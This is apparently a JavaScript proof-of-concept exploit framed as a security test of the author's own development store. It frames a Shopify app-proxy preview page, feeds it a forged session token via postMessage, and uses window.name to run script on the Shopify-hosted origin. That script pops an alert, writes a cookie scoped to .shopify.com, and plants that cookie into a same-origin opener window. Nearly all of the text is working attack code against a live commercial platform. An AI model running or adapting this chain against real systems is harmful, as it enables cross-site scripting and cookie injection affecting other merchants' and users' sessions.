/* Test script for our own development store. Holds no secrets. */
var d0=document.getElementById('zq1648');d0.innerHTML='<p>Security test page of our own development store.</p><button id="zqgo">Open</button><pre id="zqlog" style="white-space:pre-wrap"></pre>';
(function(){
  /* #m=alert|frame|start|top & i=own app product number & x=1 to delete & s=own app session & t=own app token */
  var p=new URLSearchParams(location.hash.slice(1)), m=p.get('m')||'alert', L=document.getElementById('zqlog'), B=document.getElementById('zqgo');
  var O='https://mc-proxy.shopify.com';
  function log(x){L.textContent+=x+'\n';}
  if(m==='start'){ B.onclick=function(){ p.set('m','top'); window.open(location.pathname+'#'+p.toString(),'zqattack'); location.href=O+'/1251839/images/svg/InfoMinor.svg'; }; return; }
  B.remove();
  var c='zqtest='+m+'; Domain=.shopify.com; Path=/accounts/zq; Secure; SameSite=None'+(p.get('x')?'; Max-Age=0':''), code='alert(document.domain)';
  if(m==='frame') code='document.cookie='+JSON.stringify(c)+';parent.postMessage({zq:"frame wrote on "+document.domain},"*")';
  if(m==='top') code='('+function(c){
    var er,n=0,i=setInterval(function(){ n++; try{ var w=parent.opener,d=w.document; if(w.location.host===location.host&&d.readyState==='complete'){ clearInterval(i); d.cookie=c;
      parent.postMessage({zq:'top-level window written from '+document.domain,url:w.location.href,isTop:w.top===w},'*'); return; } }catch(e){ er=String(e); }
      if(n>40){clearInterval(i);parent.postMessage({zq:'no same-origin opener',err:er},'*');} },500);
  }+')('+JSON.stringify(c)+')';
  var u=O+'/1251839/ebay/preview/'+parseInt(p.get('i'),10)+'?embedded=1&host='+btoa(location.host+'/admin').replace(/=+$/,'')+'&session='+p.get('s');
  var f=document.createElement('iframe'), sent=0; f.name=code; f.style.cssText='width:100%;height:420px'; f.src=u;
  addEventListener('message',function(e){ if(e.origin!==O) return; var d=e.data||{}; if(d.zq){ log(JSON.stringify(d,null,1)); return; }
    var a=d.payload||{}; if(a.type==='APP::SESSION_TOKEN::REQUEST'){ if(sent++<3) log('token request answered '+sent);
      e.source.postMessage({type:'dispatch',payload:{type:'APP::SESSION_TOKEN::RESPOND',group:'SessionToken',payload:{sessionToken:p.get('t')}}},O); } });
  d0.insertBefore(f,d0.firstChild);
})();
